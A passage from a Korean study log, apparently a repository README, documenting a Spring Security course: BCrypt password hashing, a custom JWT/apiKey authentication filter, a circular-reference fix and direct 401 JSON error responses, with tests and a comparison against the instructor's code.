- **100강 — 필터와 인터셉터**: 필터는 요청이 서버에 닿자마자(DispatcherServlet 전) 가로채는 "정문 경비", 인터셉터는 그 다음(컨트롤러 직전)의 "교실 앞 선생님". 시큐리티의 인증·인가는 **필터**에서 일어납니다. 권한이 없으면 액션 메서드는 아예 실행되지 않습니다.
- **101~103강 — 우리가 시큐리티에 맞춘다**: 시큐리티의 필터 중 `UsernamePasswordAuthenticationFilter` 근처에서 "인증됐나" 를 판단합니다. 그 **전에** 우리 필터가 JWT·apiKey 를 해석해 시큐리티가 이해하는 형태로 바꿔 줘야 합니다.
  타임리프(폼 로그인·세션)는 시큐리티 기본 기능만으로 되지만, REST API + JWT 는 이 "번역" 작업이 필요해서 일이 많습니다 → 070~073.

**확인**
- `./gradlew test` — 110개 통과 (3개 추가). 의존성만 넣은 상태에서는 76개 실패를 확인한 뒤 설정을 추가
- Postman CLI — requests 28 · assertions 33 · failed 0
- bootRun → curl (위 캡처 2장), 브라우저 기본 로그인 폼

## 069 · 비밀번호 암호화 (BCrypt, checkPassword)

> 변경분: [`068...069`](https://github.com/zoek1211/auth/compare/068...069) · 강의 104강 · 강사 [`104`](https://github.com/jhs512/p-14181-2/tree/104)

시큐리티 의존성에 들어 있는 `PasswordEncoder` 로, 1강부터 평문이던 비밀번호를 **BCrypt 해시**로 저장합니다.

**바꾼 점**
- [`SecurityConfig`](https://github.com/zoek1211/auth/blob/069/src/main/java/com/back/global/security/SecurityConfig.java) — `@Bean PasswordEncoder passwordEncoder()` = `BCryptPasswordEncoder`
- [`MemberService`](https://github.com/zoek1211/auth/blob/069/src/main/java/com/back/domain/member/member/service/MemberService.java)
  - `join`: `passwordEncoder.encode(password)` 후 저장
  - `checkPassword(member, password)`: `matches` 가 false 면 **401-1** `비밀번호가 일치하지 않습니다.`
- [`ApiV1MemberController.login`](https://github.com/zoek1211/auth/blob/069/src/main/java/com/back/domain/member/member/controller/ApiV1MemberController.java) — 평문 `equals` → `memberService.checkPassword`
- 테스트: 회원 t6 의 resultCode `401-2` → `401-1`(계약 변경), `MemberServiceTest` **t9**(해시 형식·회원마다 다른 해시), **t10**(checkPassword)

**핵심 코드**

```java
// SecurityConfig (069)
@Bean
public PasswordEncoder passwordEncoder() {
    return new BCryptPasswordEncoder();
}

// MemberService (069)
public Member join(String username, String password, String nickname) {
    ...
    password = passwordEncoder.encode(password);      // "1234" → "$2a$10$Rqjs..."
    Member member = new Member(username, password, nickname);
    return memberRepository.save(member);
}

public void checkPassword(Member member, String password) {
    if (!passwordEncoder.matches(password, member.getPassword()))   // 평문을 같은 솔트로 해시해서 비교
        throw new ServiceException("401-1", "비밀번호가 일치하지 않습니다.");
}
```

**실행 확인** — H2 콘솔(068 의 `sameOrigin` 덕분에 iframe 화면이 그려짐)에서 회원 테이블

![MEMBER 테이블: 다섯 명 모두 비밀번호 1234 인데 PASSWORD 가 서로 다른 $2a$10$... 해시](docs/images/h2-bcrypt-password.png)

![로그인 1234 → 200 / wrong → 401-1](docs/images/curl-login-bcrypt.png)

**코드 읽기 — 104강**
- **왜 암호화해서 저장하나?** ① 해킹당해도 원문이 털리지 않는다 ② 내부 직원(개발자)이 악용할 수 없다 ③ 법(개인정보 보호)으로 정해져 있다.
- **왜 복호화가 불가능한 방식(해시)인가?** 되돌릴 수 있으면 열쇠(키)를 훔친 사람이 전부 되돌립니다. 서버도 원문을 알 필요가 없습니다 — 로그인 때 입력값을 **같은 방식으로** 해시해 비교하면 됩니다.
- **같은 "1234" 인데 해시가 다 다르다**(위 캡처): BCrypt 는 매번 랜덤 **솔트**를 섞고, 솔트를 해시 문자열 안에(`$2a$10$` 뒤 22자) 같이 저장합니다. `matches` 는 그 솔트를 꺼내 입력값을 다시 해시합니다.
  그래서 `equals` 로는 비교할 수 없고, "해시 → 원문" 표(레인보우 테이블)도 소용없습니다. `$10$` 은 비용(2¹⁰ 번 반복) — 일부러 느리게 만들어 무차별 대입을 어렵게 합니다.
- **암호화를 `join` 한 곳에서**: 가입 API·샘플 데이터 모두 `join` 을 거칩니다(19강에서 중복 체크를 서비스에 둔 이유와 같음).
- **기존 dev DB 주의**: `db_dev.mv.db` 에는 평문 `1234` 가 들어 있습니다. `matches("1234", "1234")` 는 false 라서 **로그인이 안 됩니다**.
  `BaseInitData` 는 회원이 0명일 때만 샘플을 만들므로, 파일을 지우고(`rm db_dev.mv.db`) 다시 실행해야 합니다.
- **resultCode 변경**: 비밀번호 불일치는 V4 까지 `401-2` 였지만, 강사 코드가 `checkPassword` 로 옮기며 `401-1` 로 바꿨습니다. 다음 구간을 따라가기 위해 맞췄습니다(테스트·Postman 설명 갱신).

**남은 문제** — `PasswordEncoder` 가 `SecurityConfig` 에 있는 것이 108강에서 순환참조를 일으킵니다 → 071

**확인**
- `./gradlew test` — 112개 통과 (2개 추가)
- Postman CLI — requests 28 · assertions 33 · failed 0
- bootRun → H2 콘솔, curl (위 캡처)

## 070 · CustomAuthenticationFilter 를 시큐리티 체인에 끼우기 (로그 레벨 DEBUG)

> 변경분: [`069...070`](https://github.com/zoek1211/auth/compare/069...070) · 강의 105~107강 · 강사 [`105`](https://github.com/jhs512/p-14181-2/tree/105) ~ [`107`](https://github.com/jhs512/p-14181-2/tree/107)

시큐리티는 우리 토큰(apiKey·JWT)을 모릅니다(99강). 시큐리티가 "인증됐나?" 를 판단하기 **전에** 우리 방식대로 인증을 처리해 줄
**커스텀 필터**의 자리를 먼저 만듭니다. 이번 단계의 필터는 아직 로그만 남기고 통과시킵니다.

**바꾼 점**
- [`CustomAuthenticationFilter`](https://github.com/zoek1211/auth/blob/070/src/main/java/com/back/global/security/CustomAuthenticationFilter.java) (새 파일) — `OncePerRequestFilter` 를 상속하는 `@Component`. 요청 URL 을 DEBUG 로그로 남기고 `filterChain.doFilter`
- [`SecurityConfig`](https://github.com/zoek1211/auth/blob/070/src/main/java/com/back/global/security/SecurityConfig.java) — `.addFilterBefore(customAuthenticationFilter, UsernamePasswordAuthenticationFilter.class)`
- [`application.yaml`](https://github.com/zoek1211/auth/blob/070/src/main/resources/application.yaml) — `logging.level.com.back: DEBUG` (106강)
- 테스트: `SecurityConfigTest` **t4**(체인 안 위치: SecurityContextHolderFilter 뒤 · AuthorizationFilter 앞), **t5**(한 요청에 로그가 **정확히 한 번**)

**핵심 코드**

```java
// CustomAuthenticationFilter (070)
@Component
@RequiredArgsConstructor
public class CustomAuthenticationFilter extends OncePerRequestFilter {   // 한 요청에 딱 한 번
    @Override
    protected void doFilterInternal(HttpServletRequest request, HttpServletResponse response, FilterChain filterChain) throws ServletException, IOException {
        logger.debug("Processing request for " + request.getRequestURI());   // DEBUG → yaml 에서 com.back 을 DEBUG 로
        filterChain.doFilter(request, response);   // 다음 필터로. 빠지면 컨트롤러에 못 간다 (107강 실험 2)
    }
}

// SecurityConfig (070)
http
    ...
    // 시큐리티의 "아이디/비밀번호 로그인" 필터보다 먼저 → 인가 판단 전에 우리 인증을 끝내 둘 자리
    .addFilterBefore(customAuthenticationFilter, UsernamePasswordAuthenticationFilter.class);
```

```yaml
# application.yaml (070)
logging:
  level:
    com.back: DEBUG   # 우리 패키지만 DEBUG. 전체를 DEBUG 로 하면 스프링 로그에 묻힌다
```

**실행 확인** — 평소 상태: 응답은 그대로, 로그에 한 줄

![curl /api/v1/posts/1 → 정상 응답, 로그 DEBUG Processing request for /api/v1/posts/1](docs/images/curl-filter-debug-log.png)

**107강 실험** (커밋하지 않은 임시 수정으로 실행한 뒤 되돌림)

![실험1: /api/ 면 필터가 404-1 메롱 을 직접 응답 / 실험2: doFilter 주석 → 200 인데 본문 0바이트](docs/images/curl-filter-experiment.png)

**코드 읽기 — 105~107강**
- **왜 `UsernamePasswordAuthenticationFilter` 앞인가?** 시큐리티 체인 끝의 `AuthorizationFilter` 가 "이 요청은 인증돼 있나?" 를 봅니다.
  그 전에 우리 필터가 요청의 apiKey·토큰을 읽어 "이 사람은 user1" 이라고 알려 줘야 합니다(102강). 기준이 된 필터는 시큐리티 기본 로그인 폼을 처리하는 필터로,
  "인증을 처리하는 필터들이 모인 위치" 를 가리키는 표지판 역할입니다. t4 가 실제 체인에서 위치를 확인합니다.
- **`OncePerRequestFilter` 인 이유**: `@Component` 로 등록한 `Filter` 는 스프링 부트가 **일반 서블릿 필터로도 자동 등록**합니다.
  시큐리티 체인에도 넣었으니 그냥 `Filter` 라면 같은 요청에 두 번 불립니다. 부모 클래스가 "이미 실행됨" 표시를 요청에 남겨 두 번째를 건너뜁니다 → t5 가 "로그 정확히 한 번" 으로 확인.
- **`System.out.println` 대신 `logger.debug`**(105강): 레벨로 켜고 끌 수 있고, 시간·스레드·클래스가 같이 찍힙니다. 기본 레벨이 INFO 라 DEBUG 는 안 보이므로 yaml 에서 우리 패키지만 DEBUG 로 낮췄습니다(106강).
- **필터는 컨트롤러 "앞" 에 있다**(실험 1): 필터가 응답을 직접 쓰고 `return` 하면 컨트롤러는 실행조차 안 됩니다. 112강에서 "인증 실패를 필터가 JSON 으로 바로 응답" 하는 것이 이 원리입니다.
- **`doFilter` 를 안 부르면**(실험 2): 다음 필터 → 컨트롤러로 이어지지 않고, 아무도 응답을 쓰지 않아 빈 200 이 나갑니다. 필터의 기본 규칙은 "할 일을 하고 반드시 넘긴다" 입니다.

**남은 문제** — 필터가 아직 아무것도 안 합니다. 다음은 요청에서 apiKey·accessToken 을 꺼내기 → 071

**확인**
- `./gradlew test` — 114개 통과 (2개 추가)
- Postman CLI — requests 28 · assertions 33 · failed 0
- bootRun → curl + 로그, 107강 실험 2개 (위 캡처)

## 071 · 필터가 apiKey·accessToken 을 읽는다 + PasswordEncoder 를 AppConfig 로 (순환참조 해결)

> 변경분: [`070...071`](https://github.com/zoek1211/auth/compare/070...071) · 강의 108~109강 · 강사 [`108`](https://github.com/jhs512/p-14181-2/tree/108) · [`108-2`](https://github.com/jhs512/p-14181-2/tree/108-2)

필터가 `Rq.getActor()` 와 같은 규칙(헤더 우선, 없으면 쿠키)으로 요청에서 apiKey·accessToken 을 꺼내 로그로 남깁니다.
인증은 아직 `Rq` 가 합니다. 필터에 `Rq` 를 주입하자 **순환참조**로 서버가 뜨지 않았고, `PasswordEncoder` 빈을 옮겨 해결했습니다.

**바꾼 점**
- [`CustomAuthenticationFilter`](https://github.com/zoek1211/auth/blob/071/src/main/java/com/back/global/security/CustomAuthenticationFilter.java)
  - `Rq` 주입
  - `/api/` 가 아닌 요청, 로그인·로그아웃·가입은 바로 통과
  - Authorization 헤더 `Bearer {apiKey} {accessToken}` 또는 쿠키에서 꺼내 DEBUG 로그
- [`Rq`](https://github.com/zoek1211/auth/blob/071/src/main/java/com/back/global/rq/Rq.java) — `getHeader`, `getCookieValue` 를 private → **public** (필터가 빌려 씀)
- [`AppConfig`](https://github.com/zoek1211/auth/blob/071/src/main/java/com/back/global/app/AppConfig.java) — `@Bean PasswordEncoder` 를 [`SecurityConfig`](https://github.com/zoek1211/auth/blob/071/src/main/java/com/back/global/security/SecurityConfig.java) 에서 이사 (108-2강)
- 테스트: `SecurityConfigTest`
  - **t6** 헤더에서 꺼내기, **t7** 쿠키에서 꺼내기
  - **t8** 통과 목록: Swagger, 쓰레기 쿠키를 단 로그인, 잘못된 헤더를 단 가입이 모두 정상이고 `apiKey :` 로그가 없다
  - **t9** Bearer 형식이 아닌 헤더 → 필터가 막지 않고 Rq 가 401-2

**핵심 코드**

```java
// CustomAuthenticationFilter (071)
private static final List<String> PERMIT_ALL_URIS = List.of(
        "/api/v1/members/login", "/api/v1/members/logout",
        "/api/v1/members"            // 가입. 강사 코드는 /api/v1/members/join 이지만 실제 URL 은 POST /api/v1/members
);
private final Rq rq;                 // 헤더·쿠키 읽는 법은 Rq 에 이미 있다

protected void doFilterInternal(...) {
    logger.debug("Processing request for " + request.getRequestURI());

    if (!request.getRequestURI().startsWith("/api/")) { filterChain.doFilter(request, response); return; }
    if (PERMIT_ALL_URIS.contains(request.getRequestURI())) { filterChain.doFilter(request, response); return; }

    String apiKey = "";
    String accessToken = "";
    String headerAuthorization = rq.getHeader("Authorization", "");

    if (!headerAuthorization.isBlank()) {          // 헤더가 있으면 헤더만 (Rq.getActor 와 같은 규칙)
        if (headerAuthorization.startsWith("Bearer ")) {
            String[] bits = headerAuthorization.split(" ", 3);
            apiKey = bits[1];
            accessToken = bits.length == 3 ? bits[2] : "";
        } else {
            logger.debug("Authorization 헤더가 Bearer 형식이 아님 → Rq 에서 401-2");   // 강사 코드는 여기서 throw
        }
    } else {
        apiKey = rq.getCookieValue("apiKey", "");
        accessToken = rq.getCookieValue("accessToken", "");
    }

    logger.debug("apiKey : " + apiKey);
    logger.debug("accessToken : " + accessToken);
    filterChain.doFilter(request, response);
}

// AppConfig (071, 108-2강) — SecurityConfig 에서 이사
@Bean
public PasswordEncoder passwordEncoder() {
    return new BCryptPasswordEncoder();
}
```

**문제 재현 — 108강: 필터에 `Rq` 만 주입했을 때**

![APPLICATION FAILED TO START: customAuthenticationFilter → rq → memberService → securityConfig → customAuthenticationFilter 순환](docs/images/circular-reference.png)

**해결 후 실행 확인** (apiKey·토큰은 로컬 샘플 값)

![헤더에서 apiKey user1·accessToken, 쿠키에서 apiKey user2, 로그인은 Processing 로그만](docs/images/curl-filter-read-credentials.png)

**코드 읽기 — 108~109강**
- **순환참조가 왜 생겼나?** 빈은 필요한 빈을 생성자로 받으므로, 만들기 전에 그 빈들이 먼저 있어야 합니다.
  - `customAuthenticationFilter` → `rq` → `memberService` → `passwordEncoder` 순서로 필요합니다.
  - `passwordEncoder` 는 `securityConfig` 의 `@Bean` 메서드라서 **`securityConfig` 객체가 먼저** 있어야 합니다.
  - 그런데 `securityConfig` 는 생성자로 `customAuthenticationFilter` 를 받습니다(070) → 고리.
  - 스프링 부트는 2.6 부터 순환참조를 **기본 금지**합니다(로그 마지막 줄의 `allow-circular-references` 는 "최후의 수단").
- **해결: 고리의 한 칸을 끊는다.** `PasswordEncoder` 는 시큐리티 설정과 관계없는 "도구" 입니다. 아무것도 주입받지 않는 `AppConfig` 로 옮기면 `memberService` 가 더는 `securityConfig` 를 필요로 하지 않습니다.
- **통과 목록이 필요한 이유**: 다음 단계(073)에서 필터가 인증에 실패하면 응답을 끊습니다. 로그인 요청에 만료된 쿠키가 남아 있다는 이유로 **로그인 자체가 막히면** 안 됩니다. t8 이 미리 고정해 둡니다.
- **가입 URL**: 강사 코드는 `/api/v1/members/join` 을 적었지만, 이 프로젝트(강사 코드 포함)의 가입은 `POST /api/v1/members` 입니다. 그대로 따라 적으면 가입이 통과 목록에서 빠집니다. 그래서 실제 URL 로 적었습니다(SPEC-V5 Open Question 1).
- **형식이 틀린 헤더를 아직 던지지 않는 이유**: 필터에서 던진 예외는 `GlobalExceptionHandler`(`@RestControllerAdvice`, **컨트롤러** 예외 담당)가 잡지 못합니다.
  - 112강 전까지는 결과가 500 오류 페이지가 되어, 지금의 401-2 계약(테스트 3개)을 깨뜨립니다.
  - 그래서 지금은 기록만 하고 Rq 에 맡깁니다. 던지는 것은 필터가 예외를 직접 JSON 으로 바꾸는 112강(073)에서 합니다.
- **보안 메모**: apiKey·토큰을 로그에 찍는 것은 학습용 확인입니다. DEBUG 라서 기본 레벨(INFO)인 운영에서는 나오지 않지만, 실무에서는 아예 남기지 않거나 앞 몇 글자만 남깁니다.

**남은 문제** — 인증 정보가 하나도 없는 요청도 꺼내기·로그를 다 거칩니다 → 072

**확인**
- `./gradlew test` — 118개 통과 (4개 추가)
- Postman CLI — requests 28 · assertions 33 · failed 0
- bootRun → 순환참조 재현(임시 상태), 해결 후 curl + 로그 (위 캡처)

## 072 · 인증 정보가 없는 요청은 필터가 그냥 통과시킨다

> 변경분: [`071...072`](https://github.com/zoek1211/auth/compare/071...072) · 강의 110강 · 강사 [`110`](https://github.com/jhs512/p-14181-2/tree/110)

apiKey 도 accessToken 도 없으면(비로그인) 필터는 **막지 않고** 다음으로 넘깁니다.

**바꾼 점**
- [`CustomAuthenticationFilter`](https://github.com/zoek1211/auth/blob/072/src/main/java/com/back/global/security/CustomAuthenticationFilter.java) — 둘 다 비었으면 `doFilter` 후 `return`
- 테스트: `SecurityConfigTest` **t10** — 비로그인으로 글 단건(200)·글 작성(401-1) 요청 → 필터가 두 번 다 통과시켰고, 401-1 은 컨트롤러가 냄

**핵심 코드**

```java
// CustomAuthenticationFilter (072)
boolean isApiKeyExists = !apiKey.isBlank();
boolean isAccessTokenExists = !accessToken.isBlank();

// 로그인 안 한 요청 → 막지 않는다. "누구인지 확인" 만 필터의 일, "들어가도 되는지" 는 다른 곳의 일
if (!isApiKeyExists && !isAccessTokenExists) {
    filterChain.doFilter(request, response);
    return;
}
```

**실행 확인**

![비로그인 글 단건 200, 글 작성 401-1 — 필터 로그는 둘 다 "인증 정보 없음 → 그냥 통과"](docs/images/curl-filter-anonymous.png)

**코드 읽기 — 110강**
- **왜 막지 않나?** 글 목록·단건 조회처럼 **비로그인도 쓰는 API** 가 있습니다. 필터가 "로그인한 사람만" 통과시키면 그런 API 가 전부 막힙니다.
- **역할 분리**: 이 필터는 **신분증 확인 담당**입니다(누구인가). **입장 결정 담당**(들어가도 되나)은 따로 있습니다.
  지금은 컨트롤러의 `rq.getActor()` 가, 다음 구간에서는 시큐리티 인가 설정(`authorizeHttpRequests`)이 맡습니다. 위 캡처의 401-1 은 컨트롤러가 낸 것입니다.
- **그럼 언제 막나?** 인증 정보를 **보냈는데 틀렸을 때**(없는 apiKey 등)입니다. "모르는 사람" 과 "가짜 신분증" 은 다릅니다 → 073

**남은 문제** — 인증 정보가 있어도 아직 아무것도 하지 않습니다(로그만) → 073

**확인**
- `./gradlew test` — 119개 통과 (1개 추가)
- Postman CLI — requests 28 · assertions 33 · failed 0
- bootRun → curl + 로그 (위 캡처)

## 073 · 필터에서 인증·재발급, 실패하면 필터가 JSON 응답 (입구컷)

> 변경분: [`072...073`](https://github.com/zoek1211/auth/compare/072...073) · 강의 111~112강 · 강사 [`111`](https://github.com/jhs512/p-14181-2/tree/111) · [`112`](https://github.com/jhs512/p-14181-2/tree/112)

인증 정보가 하나라도 있으면 필터가 `Rq.getActor()` 와 **같은 규칙**으로 인증·재발급합니다.
틀렸으면(형식 401-2, 없는 apiKey 401-3) **컨트롤러에 가기 전에** 필터가 직접 401 JSON 을 씁니다.
시큐리티에 인증 결과를 넘기는 일은 아직 하지 않습니다(준비 완료 — 다음 구간).

**바꾼 점**
- [`CustomAuthenticationFilter`](https://github.com/zoek1211/auth/blob/073/src/main/java/com/back/global/security/CustomAuthenticationFilter.java)
  - `MemberService` 주입
  - `authenticate()`: accessToken payload → `new Member(id, username, name)`, 없거나 무효면 `findByApiKey` (없으면 401-3), 무효 토큰이면 재발급
  - Bearer 형식이 아니면 401-2 를 **던진다** (071 에서 미뤄 둔 것)
  - `doFilterInternal`: `try { authenticate } catch (ServiceException) { writeErrorResponse; return; }` 후 `doFilter`
- [`Rq`](https://github.com/zoek1211/auth/blob/073/src/main/java/com/back/global/rq/Rq.java) — `setHeader` 를 **public** 으로 (필터가 재발급 토큰을 헤더로 내려 줌)
- 테스트 (6개 수정 · 4개 추가)
  - 글·댓글 작성/수정/삭제의 "없는 apiKey → 401-3" 6개: `handler().methodName(...)` → `result.getHandler()` 가 **null**
    (필터가 막아 컨트롤러에 가지 않음. 강사 코드는 handler 검사를 지움)
  - `SecurityConfigTest`
    - t9: 401-2 를 필터가 응답하고 handler null
    - **t11** 401-3 JSON 이 `application/json;charset=UTF-8` + 한글 msg
    - **t12** 올바른 apiKey → 필터 인증 성공 → 컨트롤러
    - **t13** apiKey 없이 무효 토큰만 → 401-3 (계약 변화 고정)
    - **t14** 필터·Rq 중복 재발급: 쿠키 2개, 헤더 = 마지막 쿠키
- Postman: "글 작성 - 없는 apiKey" 에 Content-Type·한글 msg 검사 추가 (assertions 33 → 34)

**핵심 코드**

```java
// CustomAuthenticationFilter (073)
@Override
protected void doFilterInternal(HttpServletRequest request, HttpServletResponse response, FilterChain filterChain) throws ServletException, IOException {
    logger.debug("Processing request for " + request.getRequestURI());

    try {
        authenticate(request);                        // 틀리면 ServiceException
    } catch (ServiceException e) {
        writeErrorResponse(response, e.getRsData());  // 112강: 필터 예외는 GlobalExceptionHandler 가 못 잡는다 → 직접 응답
        return;                                       // 다음으로 넘기지 않는다 = 컨트롤러 실행 안 됨
    }

    filterChain.doFilter(request, response);          // try 밖: 아래(컨트롤러)의 예외를 "인증 실패" 로 바꾸지 않게
}

private void authenticate(HttpServletRequest request) {
    // ... 071~072 와 같다: 통과 목록, 헤더/쿠키에서 꺼내기, 둘 다 없으면 return
    Member member = null;
    boolean isAccessTokenValid = false;

    if (isAccessTokenExists) {
        Map<String, Object> payload = memberService.payload(accessToken);
        if (payload != null) {
            member = new Member((int) payload.get("id"), (String) payload.get("username"), (String) payload.get("name"));
            isAccessTokenValid = true;
        }
    }

    if (member == null)
        member = memberService.findByApiKey(apiKey)
                .orElseThrow(() -> new ServiceException("401-3", "API 키가 유효하지 않습니다."));

    if (isAccessTokenExists && !isAccessTokenValid) {   // 88강과 같은 재발급
        String actorAccessToken = memberService.genAccessToken(member);
        rq.setCookie("accessToken", actorAccessToken);
        rq.setHeader("Authorization", actorAccessToken);
    }
}

private void writeErrorResponse(HttpServletResponse response, RsData<Void> rsData) throws IOException {
    response.setStatus(rsData.statusCode());                    // "401-3" → 401
    response.setContentType("application/json;charset=UTF-8");  // 문자셋이 없으면 한글이 깨진다
    response.getWriter().write("""
            {
                "resultCode": "%s",
                "msg": "%s"
            }
            """.formatted(rsData.resultCode(), rsData.msg()));
}
```

**문제 재현 — 111강 상태: 필터가 던지기만 하고 잡지 않으면**

![필터의 ServiceException 401-3 → Servlet.service() threw exception → HTTP 500 Internal Server Error](docs/images/curl-filter-exception-500.png)

**해결 후 (112강)** (apiKey 는 로컬 샘플 값)

![없는 apiKey → 401 application/json;charset=UTF-8 401-3, Bearer 아님 → 401-2, user1 → 인증 성공, 비로그인 → 그냥 통과](docs/images/curl-filter-401-json.png)

![Postman CLI: 작성 - 없는 apiKey (401-3) — 필터 응답: UTF-8 JSON, 한글 msg Pass, requests 28 assertions 34 failed 0](docs/images/postman-filter-401.png)

**코드 읽기 — 111~112강**
- **왜 500 이었나?** `@RestControllerAdvice`(`GlobalExceptionHandler`)는 **DispatcherServlet 안**(컨트롤러)에서 난 예외만 처리합니다. 필터는 그보다 바깥이라,
  필터의 예외는 서블릿 컨테이너(톰캣)까지 올라가고 → 스프링 부트의 `/error` 가 500 을 냅니다. 그래서 필터 안에서 직접 잡아 응답을 씁니다.
- **입구컷**: 틀린 신분증이면 건물(컨트롤러)에 들어가기도 전에 돌려보냅니다. 컨트롤러·서비스·DB 트랜잭션까지 갈 필요가 없습니다. 테스트에서는 `result.getHandler()` 가 null 인 것으로 확인합니다.
- **`doFilter` 를 `try` 밖에 둔 이유**(강사 코드는 `work()` 안에서 `doFilter` 까지 하고 통째로 `try`):
  안쪽 필터·컨트롤러에서 `ServiceException` 이 새어 나오면 그것까지 "인증 실패 JSON" 으로 바뀌어 원인이 가려집니다. 인증 단계만 감쌌습니다.
- **`charset=UTF-8`**: `getWriter()` 는 `Content-Type` 의 문자셋으로 글자를 바이트로 바꿉니다. 문자셋이 없으면 서블릿 기본값 ISO-8859-1 이라 한글은 `?` 가 됩니다.
  `jsonPath` 는 알아서 맞춰 읽어 통과해 버리므로, t11 은 바이트를 UTF-8 로 직접 읽어 확인합니다.
- **계약 변화 하나 (t13)**: apiKey 없이 **무효** accessToken 만 보내면 V4 까지는 Rq 가 `401-1`(apiKey 필수)이었습니다.
  이제는 필터가 먼저 `findByApiKey("")` 를 해서 `401-3` 입니다. 강사 코드와 같은 동작이라 그대로 두고 테스트로 고정했습니다. (유효한 토큰만 보내면 필터는 통과, Rq 가 여전히 401-1)
- **아직 "준비 중"**: 인증은 필터에서 끝났지만 그 결과(회원)를 **시큐리티에 알려 주지 않았습니다**. 그래서
  - 컨트롤러의 `rq.getActor()` 가 같은 인증을 한 번 더 합니다 (apiKey 인증이면 SELECT 도 두 번)
  - 재발급도 두 번 → `Set-Cookie: accessToken` 이 2개 (t14). 브라우저는 같은 이름이면 **마지막** 값을, 헤더는 `setHeader` 라 하나만 남습니다.
  - 시큐리티 설정은 여전히 `permitAll` — 인가는 컨트롤러 `if` 문
  - 다음 구간: 필터가 인증 결과를 `SecurityContextHolder` 에 넣고, `rq.getActor()` 는 거기서 꺼내기만, 인가는 시큐리티 설정으로.

**남은 문제** — 인증 중복(필터 + Rq), 인가는 아직 컨트롤러 `if` → 다음 구간

**확인**
- `./gradlew test` — 123개 통과 (4개 추가, 7개 수정)
- Postman CLI — requests 28 · assertions 34 · failed 0
- bootRun → 111강 상태 재현(임시 수정 후 되돌림), 112강 curl + 로그 (위 캡처)

## 074 · 정리: V5 강의 코드와 다른 점

> 변경분: [`073...074`](https://github.com/zoek1211/auth/compare/073...074)

강사 저장소 [`112`](https://github.com/jhs512/p-14181-2/tree/112) 와 이 저장소 [`073`](https://github.com/zoek1211/auth/tree/073) 의 메인 코드를 주석·import 를 빼고 비교했습니다.
**API 계약은 같습니다.** URL, 헤더 형식, resultCode·msg, 응답 필드(`MemberWithUsernameDto`, `AdmPostCountResBody.all`), JWT claims(`id`, `username`, `name`), 재발급 규칙, 클래스 이름이 일치합니다.
V4 까지의 표에 적은 차이 외에 새로 생긴 차이는 아래 표가 전부입니다.

> 태그 번호 주의: 이 저장소 태그(`055`~`074`)는 **커밋 일련번호**, 강사 태그(`081`~`112`)는 **강의 번호**입니다.

| 구분 | 강사 코드 (`081`~`112`) | 이 저장소 (`056`~`073`) |
|---|---|---|
| 81~84강 테스트 | 테스트 → 구현을 다른 태그로 | 커밋 하나씩. **`RqTest` t8**: DB 에 없는 id(999999)의 토큰도 인증 통과 = DB 를 안 본다는 증명 |
| 84~86강 테스트 | 같은 트랜잭션에서 작성자 확인 | `em.flush(); em.clear();` 후 확인 (영속성 컨텍스트가 토큰으로 만든 객체를 돌려주는 함정, 057) |
| 86강 `payload()` | `name` 이 없는 토큰도 payload 반환 (`name` = null) | `username`·`name` 중 하나라도 없으면 **null**(무효 토큰) → apiKey 로 인증·재발급. `AuthTokenServiceTest` t7 |
| 87~88강 테스트 | - | 회원 t23·t24(토큰 인증에도 DB 최신값), **t25~t28** (재발급 헤더·쿠키, 재발급 토큰 재사용, 로그인→만료→재발급 흐름) |
| 89강 만료 실험 | `089`(만료 10초) → `089-2`(20분 복구) 두 커밋 | 설정은 그대로, 실행 인자 `--custom.accessToken.expirationSeconds=10` 로 확인(캡처) + 만료 토큰 테스트 |
| 89강 Postman | (GUI 설명) | **콜렉션 수준 Post-response** 스크립트가 응답 `Authorization` 헤더로 `accessToken` 변수 갱신, 재발급 요청 2개 |
| 90~94강 Swagger | 새 관리자 API 에 `@Operation` 없음 | `@Operation(summary = ...)` 추가 (다른 API 와 같은 모양) |
| 94-3강 테스트 | 글 수 API 권한 테스트 없음 | `ApiV1AdmPostControllerTest` t2: user1 → 403-1, 인증 없음 → 401-1 (SPEC OQ4) |
| 96~97강 커밋 | `096`(의존성만, 테스트 76개 실패) → `097`(SecurityConfig) | 커밋 하나(068). 기본 동작(로그인 폼·401)은 실행 캡처로 |
| 104강 테스트 | - | `MemberServiceTest` t9(`$2a$` 형식, 같은 비밀번호도 회원마다 다른 해시), t10(`checkPassword`) |
| 105~107강 | 필터 등록 | + `SecurityConfigTest` **t4**(체인 안 위치), **t5**(`OncePerRequestFilter` → 로그 정확히 1번). 107강 실험은 임시 수정으로 실행 후 되돌리고 캡처 |
| 108강 통과 목록 | `/api/v1/members/join` (없는 URL) | **`/api/v1/members`** (실제 가입 URL, SPEC OQ1). t8: 잘못된 헤더로도 가입 201 |
| 108강 Bearer 형식 오류 | 필터가 바로 401-2 를 던짐 → 112강 전까지 **500** | 071~072 는 기록만 하고 `Rq` 가 401-2 → 073 에서 던짐 (각 커밋 테스트 통과) |
| 108·111강 커밋 | `108`(순환참조로 앱 안 뜸), `111`(t11 실패) | `108`+`108-2`, `111`+`112` 를 각각 합침. 실패 화면은 README 에 재현 캡처 |
| 112강 구조 | `work()` 안에서 `doFilter` 까지 하고 통째로 `try` | `authenticate()` 만 `try`, `doFilter` 는 **try 밖** (아래 필터·컨트롤러의 예외를 인증 실패로 바꾸지 않게) |
| 112강 응답 | `application/json` | **`application/json;charset=UTF-8`** (문자셋이 없으면 한글 msg 가 `?`, SPEC OQ2). t11 이 바이트를 UTF-8 로 읽어 확인 |
| 112강 테스트 | 글 작성 401-3 의 `handler()` 검사를 **삭제** | 글·댓글 작성/수정/삭제 6개를 `result.getHandler()` 가 **null** 로 바꿔 "컨트롤러에 안 갔다" 를 검사. t12~t14 추가 |
| 112강 계약 변화 | (설명 없음) | apiKey 없이 무효 토큰만 → `401-1` 에서 `401-3` 으로 바뀌는 것을 t13 으로 고정 |
| 로그 레벨 | `com.back: DEBUG` (공통 `application.yaml`) | 같음. 필터가 apiKey·토큰을 DEBUG 로 찍으므로 주석·README 에 "운영에서는 INFO" 를 명시 (SPEC OQ3: prod 전용 설정 파일은 아직 없어 강의대로 둠) |
| 주석 | 거의 없음 | 강의 번호와 이유 (detached 회원 객체, 재발급 조건, 순환참조, `OncePerRequestFilter`, 필터 예외와 `@RestControllerAdvice`, charset) |

**계획 체크**: [`tasks/plan-v5.md`](tasks/plan-v5.md) 모두 완료, [`SPEC-V5.md`](SPEC-V5.md) Success Criteria 모두 확인 (push 는 요청 시)

